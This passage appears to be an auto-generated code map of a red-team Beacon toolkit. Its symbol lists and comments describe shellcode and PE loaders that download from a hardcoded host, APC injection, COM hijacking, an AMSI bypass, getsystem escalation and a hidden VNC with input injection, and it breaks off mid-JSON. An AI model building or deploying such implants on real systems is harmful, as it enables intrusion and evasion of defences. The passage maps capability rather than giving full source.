    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
```

#### `sudo.c`

```mermaid
classDiagram
  direction LR
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
  }
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
  }
```

---

## Code Property Graph

Machine-readable Code Property Graph (CPG) in JSON-LD format. This block allows AI agents to parse the full structural graph without additional file reads. Compatible with GraphRAG pipelines.

```json
{"@context": "https://schema.org", "analysis": {"communities": [{"cohesion": 1.0, "id": 0, "label": "root", "size": 6}], "god_nodes": [{"node_id": "beacon.h", "score": 10.4}, {"node_id": "loader_fluc.c", "score": 9.8}, {"node_id": "loader.c", "score": 7.2}, {"node_id": "desktop_vnc.c", "score": 6.7}, {"node_id": "shellcodeloader.c", "score": 5.8}, {"node_id": "sudo.c", "score": 4.1}, {"node_id": "getsystem.c", "score": 2.9}, {"node_id": "loader2.c", "score": 1.7}, {"node_id": "build.sh", "score": 0.0}], "surprising_connections": []}, "edges": [{"confidence": "EXTRACTED", "relation": "imports", "source": "beacon.h", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "desktop_vnc.c", "target": "winsock2.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "desktop_vnc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "wininet.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdio.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdlib.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "string.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "process.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "tlhelp32.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "sudo.c", "target": "beacon.h"}], "generator": "readmenator", "metadata": {"edge_count": 25, "file_count": 9, "language_count": 3, "symbol_count": 286}, "nodes": [{"id": "beacon.h", "kind": "module", "label": "beacon.h", "language": "h", "sha256": "eafbe98058a9ecf5", "symbol_count": 4, "symbols": [{"kind": "struct", "line": 6, "name": "datap"}, {"kind": "macro", "line": 2, "name": "BEACON_H", "signature": "#define BEACON_H"}, {"kind": "macro", "line": 22, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 23, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}]}, {"id": "build.sh", "kind": "module", "label": "build.sh", "language": "sh", "sha256": "47b6c85d9381e8f2", "symbol_count": 0, "symbols": []}, {"id": "desktop_vnc.c", "kind": "module", "label": "desktop_vnc.c", "language": "c", "sha256": "5fe4277fd27c236d", "symbol_count": 67, "symbols": [{"kind": "struct", "line": 103, "name": "api_t"}, {"kind": "struct", "line": 126, "name": "vnc_ctx_t"}, {"kind": "function", "line": 141, "name": "heap_get", "signature": "static void *heap_get(SIZE_T size)"}, {"kind": "function", "line": 147, "name": "heap_drop", "signature": "static void heap_drop(void *ptr)"}, {"kind": "function", "line": 153, "name": "memzero", "signature": "static void memzero(void *dst, SIZE_T len)"}, {"kind": "function", "line": 160, "name": "close_handle", "signature": "static void close_handle(HANDLE handle)"}, {"kind": "function", "line": 166, "name": "rows_differ", "signature": "static int rows_differ(const unsigned short *a, const unsigned short *b, int words)"}, {"kind": "function", "line": 176, "name": "load_module", "signature": "static void *load_module(const char *name)"}, {"kind": "function", "line": 181, "name": "proc_addr", "signature": "static void *proc_addr(void *module, const char *name)"}, {"kind": "function", "line": 188, "name": "fill_api", "signature": "static void fill_api(api_t *api)"}, {"kind": "function", "line": 215, "name": "b64_encode", "signature": "static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)"}, {"kind": "function", "line": 246, "name": "emit_b64", "signature": "static void emit_b64(const unsigned char *data, int len, const char *header)"}, {"kind": "function", "line": 277, "name": "rle_gray", "signature": "static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)"}, {"kind": "function", "line": 294, "name": "append_str", "signature": "static void append_str(char **cursor, const char *text)"}, {"kind": "function", "line": 300, "name": "append_int", "signature": "static void append_int(char **cursor, int value)"}, {"kind": "function", "line": 318, "name": "parse_tokens", "signature": "static void parse_tokens(const char *args, char tokens[8][32], int *token_count)"}, {"kind": "function", "line": 337, "name": "token_int", "signature": "static int token_int(const char *token, int fallback)"}, {"kind": "function", "line": 354, "name": "go_snap", "signature": "static void go_snap(const char *args)"}, {"kind": "function", "line": 502, "name": "rgb565_capture", "signature": "static void rgb565_capture(vnc_ctx_t *ctx)"}, {"kind": "function", "line": 559, "name": "sock_send_all", "signature": "static int sock_send_all(SOCKET sock, const char *data, int len)"}, {"kind": "function", "line": 572, "name": "sock_recv_fill", "signature": "static int sock_recv_fill(SOCKET sock, char *buffer, int len)"}, {"kind": "function", "line": 585, "name": "put_u16", "signature": "static void put_u16(char *dst, int value)"}, {"kind": "function", "line": 591, "name": "put_u32", "signature": "static void put_u32(char *dst, int value)"}, {"kind": "function", "line": 599, "name": "rfb_handshake", "signature": "static int rfb_handshake(SOCKET client, vnc_ctx_t *ctx)"}, {"kind": "function", "line": 647, "name": "send_framebuffer_update", "signature": "static void send_framebuffer_update(SOCKET client, vnc_ctx_t *ctx, int incremental)"}, {"kind": "function", "line": 710, "name": "rfb_pointer_event", "signature": "static void rfb_pointer_event(vnc_ctx_t *ctx, const char *msg, unsigned char *prev_mask)"}, {"kind": "function", "line": 740, "name": "rfb_key_event", "signature": "static void rfb_key_event(vnc_ctx_t *ctx, const char *msg)"}, {"kind": "function", "line": 839, "name": "serve_client", "signature": "static void serve_client(SOCKET client, vnc_ctx_t *ctx)"}, {"kind": "function", "line": 932, "name": "vnc_server_thread", "signature": "static DWORD WINAPI vnc_server_thread(void *arg)"}, {"kind": "function", "line": 979, "name": "go_serve", "signature": "static void go_serve(const char *args)"}, {"kind": "function", "line": 1111, "name": "go_stop", "signature": "static void go_stop(void)"}, {"kind": "function", "line": 1132, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 13, "name": "desktop", "signature": "* watch the live desktop (MITRE T1021.005). * mode = view (default) or full (mouse + keyboard * injection, a documented lab capability). * stop signal the serve thread (named event) to exit. * * Every"}, {"kind": "function", "line": 45, "name": "BeaconPrintf", "signature": "extern void BeaconPrintf(int type, const char *fmt, ...);"}, {"kind": "function", "line": 77, "name": "short", "signature": "typedef unsigned short (WINAPI *htons_t)(unsigned short);"}, {"kind": "function", "line": 78, "name": "long", "signature": "typedef unsigned long (WINAPI *htonl_t)(unsigned long);"}, {"kind": "variable", "line": 47, "name": "__imp_WSAStartup", "signature": "extern void *__imp_WSAStartup;"}, {"kind": "variable", "line": 48, "name": "__imp_WSASocketA", "signature": "extern void *__imp_WSASocketA;"}, {"kind": "variable", "line": 49, "name": "__imp_bind", "signature": "extern void *__imp_bind;"}, {"kind": "variable", "line": 50, "name": "__imp_listen", "signature": "extern void *__imp_listen;"}, {"kind": "variable", "line": 51, "name": "__imp_accept", "signature": "extern void *__imp_accept;"}, {"kind": "variable", "line": 52, "name": "__imp_send", "signature": "extern void *__imp_send;"}, {"kind": "variable", "line": 53, "name": "__imp_recv", "signature": "extern void *__imp_recv;"}, {"kind": "variable", "line": 54, "name": "__imp_closesocket", "signature": "extern void *__imp_closesocket;"}, {"kind": "variable", "line": 55, "name": "__imp_htons", "signature": "extern void *__imp_htons;"}, {"kind": "variable", "line": 56, "name": "__imp_htonl", "signature": "extern void *__imp_htonl;"}, {"kind": "variable", "line": 57, "name": "__imp_select", "signature": "extern void *__imp_select;"}, {"kind": "variable", "line": 58, "name": "__imp_ioctlsocket", "signature": "extern void *__imp_ioctlsocket;"}, {"kind": "variable", "line": 59, "name": "__imp_LoadLibraryA", "signature": "extern void *__imp_LoadLibraryA;"}, {"kind": "variable", "line": 60, "name": "__imp_GetModuleHandleA", "signature": "extern void *__imp_GetModuleHandleA;"}, {"kind": "variable", "line": 61, "name": "__imp_GetProcAddress", "signature": "extern void *__imp_GetProcAddress;"}, {"kind": "variable", "line": 62, "name": "__imp_VirtualAlloc", "signature": "extern void *__imp_VirtualAlloc;"}, {"kind": "variable", "line": 63, "name": "__imp_VirtualFree", "signature": "extern void *__imp_VirtualFree;"}, {"kind": "variable", "line": 64, "name": "__imp_CreateThread", "signature": "extern void *__imp_CreateThread;"}, {"kind": "variable", "line": 65, "name": "__imp_Sleep", "signature": "extern void *__imp_Sleep;"}, {"kind": "variable", "line": 66, "name": "__imp_CloseHandle", "signature": "extern void *__imp_CloseHandle;"}, {"kind": "variable", "line": 67, "name": "__imp_GetTickCount64", "signature": "extern void *__imp_GetTickCount64;"}, {"kind": "macro", "line": 29, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 33, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 34, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}, {"kind": "macro", "line": 36, "name": "DVNC_MAX_B64", "signature": "#define DVNC_MAX_B64"}, {"kind": "macro", "line": 37, "name": "DVNC_CHUNK", "signature": "#define DVNC_CHUNK"}, {"kind": "macro", "line": 38, "name": "DVNC_EVENT_NAME", "signature": "#define DVNC_EVENT_NAME"}, {"kind": "macro", "line": 39, "name": "DVNC_DEFAULT_PORT", "signature": "#define DVNC_DEFAULT_PORT"}, {"kind": "macro", "line": 40, "name": "DVNC_DEFAULT_SCALE", "signature": "#define DVNC_DEFAULT_SCALE"}, {"kind": "macro", "line": 41, "name": "DVNC_POLL_MS", "signature": "#define DVNC_POLL_MS"}, {"kind": "macro", "line": 42, "name": "FIONBIO_IOCTL", "signature": "#define FIONBIO_IOCTL"}]}, {"id": "getsystem.c", "kind": "module", "label": "getsystem.c", "language": "c", "sha256": "7da750a6a8a4023e", "symbol_count": 9, "symbols": [{"kind": "struct", "line": 31, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 30, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 44, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 57, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Solo símbolos que SÍ están en g_symbol_table estándar", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 29, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}, {"id": "loader.c", "kind": "module", "label": "loader.c", "language": "c", "sha256": "958a601ac12e56b9", "symbol_count": 52, "symbols": [{"kind": "struct", "line": 40, "name": "_BASE_RELOCATION_ENTRY"}, {"kind": "struct", "line": 52, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS MANUALES ================================", "kind": "struct", "line": 35, "name": "DATA"}, {"kind": "type_alias", "line": 39, "name": "12", "signature": "typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;"}, {"kind": "type_alias", "line": 44, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)", "kind": "type_alias", "line": 51, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"kind": "type_alias", "line": 57, "name": "HCRYPTPROV", "signature": "typedef ULONG_PTR HCRYPTPROV;"}, {"kind": "type_alias", "line": 59, "name": "HCRYPTHASH", "signature": "typedef ULONG_PTR HCRYPTHASH;"}, {"kind": "type_alias", "line": 60, "name": "HCRYPTKEY", "signature": "typedef ULONG_PTR HCRYPTKEY;"}, {"kind": "type_alias", "line": 61, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 62, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 63, "name": "INTERNET_PORT", "signature": "typedef WORD INTERNET_PORT;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 92, "name": "my_stricmp", "signature": "static int my_stricmp(const char *s1, const char *s2)"}, {"kind": "function", "line": 105, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 113, "name": "my_strcpy", "signature": "static void my_strcpy(char* dst, const char* src)"}, {"kind": "function", "line": 118, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 127, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      char* host, int* port, ch..."}, {"doc": "================================ HOOKS ================================", "kind": "function", "line": 171, "name": "hookGetCommandLineW", "signature": "LPWSTR hookGetCommandLineW()"}, {"kind": "function", "line": 172, "name": "hookGetCommandLineA", "signature": "LPSTR hookGetCommandLineA()"}, {"kind": "function", "line": 173, "name": "hook__p___argv", "signature": "char*** __cdecl hook__p___argv(void)"}, {"kind": "function", "line": 174, "name": "hook__p___wargv", "signature": "wchar_t*** __cdecl hook__p___wargv(void)"}, {"kind": "function", "line": 175, "name": "hook__p___argc", "signature": "int* __cdecl hook__p___argc(void)"}, {"kind": "function", "line": 177, "name": "hook__wgetmainargs", "signature": "int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 183, "name": "hook__getmainargs", "signature": "int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 189, "name": "hookexit", "signature": "int __cdecl hookexit(int status)"}, {"kind": "function", "line": 200, "name": "hookExitProcess", "signature": "void __stdcall hookExitProcess(UINT statuscode)"}, {"doc": "================================ MASCARADA ================================", "kind": "function", "line": 207, "name": "masqueradeCmdline", "signature": "void masqueradeCmdline()"}, {"doc": "================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================", "kind": "function", "line": 304, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 316, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 326, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 383, "name": "my_stricmp", "signature": "my_stricmp(func_name, \"exit\") == 0 ||\n                    my_stricmp(func_name, \"_Exit\") == 0 ||\n..."}, {"kind": "function", "line": 404, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 410, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ DESCARGA ================================", "kind": "function", "line": 508, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ AES DECRYPT ================================", "kind": "function", "line": 701, "name": "DecryptAES", "signature": "void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)"}, {"doc": "================================ FUNCIÓN PRINCIPAL BOF ================================", "kind": "function", "line": 770, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include \"beacon.h\" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 29, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 30, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 47, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 50, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 65, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 66, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 67, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 68, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 70, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 71, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 72, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 73, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 74, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 75, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 76, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "loader2.c", "kind": "module", "label": "loader2.c", "language": "c", "sha256": "5043cfb5fa13a962", "symbol_count": 17, "symbols": [{"doc": "=============== SAFE MEMORY VALIDATION ===============", "kind": "function", "line": 93, "name": "IsMemoryReadableSafe", "signature": "static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)"}, {"doc": "=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============", "kind": "function", "line": 128, "name": "CorrectedAPCBasedInjection", "signature": "static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)"}, {"doc": "=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============", "kind": "function", "line": 226, "name": "FunctionalCOMHijack", "signature": "static BOOLEAN FunctionalCOMHijack()"}, {"doc": "=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============", "kind": "function", "line": 319, "name": "EnhancedVectoredExceptionHandler", "signature": "static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)"}, {"doc": "=============== ENHANCED AMSI BYPASS ===============", "kind": "function", "line": 379, "name": "EnhancedAMSIBypass", "signature": "static BOOLEAN EnhancedAMSIBypass()"}, {"doc": "=============== ENHANCED MEMORY FLUCTUATION ===============", "kind": "function", "line": 421, "name": "EnhancedMemoryFluctuationWithAdvancedVEH", "signature": "static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()"}, {"doc": "=============== MAIN APPLICATION - FULLY CORRECTED ===============", "kind": "function", "line": 477, "name": "main", "signature": "int main(int argc, char* argv[])"}, {"kind": "macro", "line": 25, "name": "APC_TARGET_DLL", "signature": "#define APC_TARGET_DLL"}, {"kind": "macro", "line": 26, "name": "REMOTE_THREADLESS_PORT", "signature": "#define REMOTE_THREADLESS_PORT"}, {"kind": "macro", "line": 27, "name": "TRIGGER_FILE", "signature": "#define TRIGGER_FILE"}, {"kind": "macro", "line": 30, "name": "MALICIOUS_CLSID", "signature": "#define MALICIOUS_CLSID"}, {"kind": "macro", "line": 31, "name": "MALICIOUS_INTERFACE_IID", "signature": "#define MALICIOUS_INTERFACE_IID"}, {"kind": "macro", "line": 32, "name": "REGISTRY_KEY_SOFTWARE_CLASSES", "signature": "#define REGISTRY_KEY_SOFTWARE_CLASSES"}, {"kind": "macro", "line": 33, "name": "TRIGGER_CLASS", "signature": "#define TRIGGER_CLASS"}, {"kind": "macro", "line": 36, "name": "VEH_EXCEPTION_CODE", "signature": "#define VEH_EXCEPTION_CODE"}, {"kind": "macro", "line": 37, "name": "VEH_NONCONTINUABLE", "signature": "#define VEH_NONCONTINUABLE"}, {"kind": "macro", "line": 38, "name": "VEH_SINGLE_STEP", "signature": "#define VEH_SINGLE_STEP"}]}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "id": "loader_fluc.c", "kind": "module", "label": "loader_fluc.c", "language": "c", "sha256": "011ef22bfb5c70f8", "symbol_count": 78, "symbols": [{"kind": "struct", "line": 36, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS ================================", "kind": "struct", "line": 77, "name": "DATA"}, {"kind": "struct", "line": 78, "name": "SLEEP_HOOK"}, {"kind": "struct", "line": 79, "name": "FLUX_CTX"}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "kind": "type_alias", "line": 8, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 9, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 10, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 11, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 12, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 13, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 14, "name": "LPCWSTR", "signature": "typedef const wchar_t* LPCWSTR;"}, {"kind": "type_alias", "line": 15, "name": "LPWSTR", "signature": "typedef wchar_t* LPWSTR;"}, {"kind": "type_alias", "line": 16, "name": "LPCSTR", "signature": "typedef const char* LPCSTR;"}, {"kind": "type_alias", "line": 17, "name": "LPSTR", "signature": "typedef char* LPSTR;"}, {"kind": "type_alias", "line": 18, "name": "LONG", "signature": "typedef long LONG;"}, {"kind": "type_alias", "line": 19, "name": "DWORD", "signature": "typedef unsigned long DWORD;"}, {"kind": "type_alias", "line": 20, "name": "WORD", "signature": "typedef unsigned short WORD;"}, {"kind": "type_alias", "line": 21, "name": "LPVOID", "signature": "typedef void* LPVOID;"}, {"kind": "type_alias", "line": 22, "name": "HANDLE", "signature": "typedef void* HANDLE;"}, {"kind": "type_alias", "line": 23, "name": "BOOL", "signature": "typedef int BOOL;"}, {"kind": "type_alias", "line": 24, "name": "UINT", "signature": "typedef unsigned int UINT;"}, {"kind": "type_alias", "line": 25, "name": "DWORD_PTR", "signature": "typedef unsigned long long DWORD_PTR;"}, {"kind": "type_alias", "line": 26, "name": "LPDWORD", "signature": "typedef DWORD* LPDWORD;"}, {"kind": "type_alias", "line": 27, "name": "LPBYTE", "signature": "typedef BYTE* LPBYTE;"}, {"kind": "type_alias", "line": 28, "name": "LPCVOID", "signature": "typedef const void* LPCVOID;"}, {"kind": "type_alias", "line": 29, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 30, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 31, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 32, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 33, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 34, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 35, "name": "LPDWORD_PTR", "signature": "typedef DWORD_PTR* LPDWORD_PTR;"}, {"kind": "type_alias", "line": 36, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"doc": "================================ AUX CRT-FREE ================================", "kind": "function", "line": 92, "name": "my_memcpy", "signature": "static void* my_memcpy(void* d, const void* s, SIZE_T n)"}, {"kind": "function", "line": 93, "name": "my_stricmp", "signature": "static int my_stricmp(const char* a, const char* b)"}, {"doc": "================================ VEH ================================", "kind": "function", "line": 98, "name": "VEH", "signature": "static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)"}, {"doc": "================================ TRAMPOLÍN + HOOK SLEEP ================================", "kind": "function", "line": 122, "name": "InstallHook", "signature": "static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)"}, {"kind": "function", "line": 137, "name": "RemoveHook", "signature": "static void RemoveHook(BYTE* target, BYTE* backup)"}, {"kind": "function", "line": 144, "name": "HookedSleep", "signature": "static void WINAPI HookedSleep(DWORD ms)"}, {"doc": "================================ PE LOADER (YA LO TENÍAS) ================================", "kind": "function", "line": 173, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 184, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 193, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 243, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 249, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ AES DECRYPT (YA LO TENÍAS) ================================", "kind": "function", "line": 361, "name": "DecryptAES", "signature": "void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)"}, {"doc": "================================ DOWNLOAD (YA LO TENÍAS) ================================", "kind": "function", "line": 405, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ PARSER ARGS ================================", "kind": "function", "line": 494, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO..."}, {"doc": "================================ GO ================================", "kind": "function", "line": 523, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS (BOF) ================================", "kind": "variable", "line": 57, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 58, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 59, "name": "__imp_VirtualAlloc", "signature": "extern PVOID __imp_VirtualAlloc;"}, {"kind": "variable", "line": 60, "name": "__imp_VirtualFree", "signature": "extern PVOID __imp_VirtualFree;"}, {"kind": "variable", "line": 61, "name": "__imp_VirtualProtect", "signature": "extern PVOID __imp_VirtualProtect;"}, {"kind": "variable", "line": 62, "name": "__imp_Sleep", "signature": "extern PVOID __imp_Sleep;"}, {"kind": "variable", "line": 63, "name": "__imp_CreateThread", "signature": "extern PVOID __imp_CreateThread;"}, {"kind": "variable", "line": 64, "name": "__imp_WaitForSingleObject", "signature": "extern PVOID __imp_WaitForSingleObject;"}, {"kind": "variable", "line": 65, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 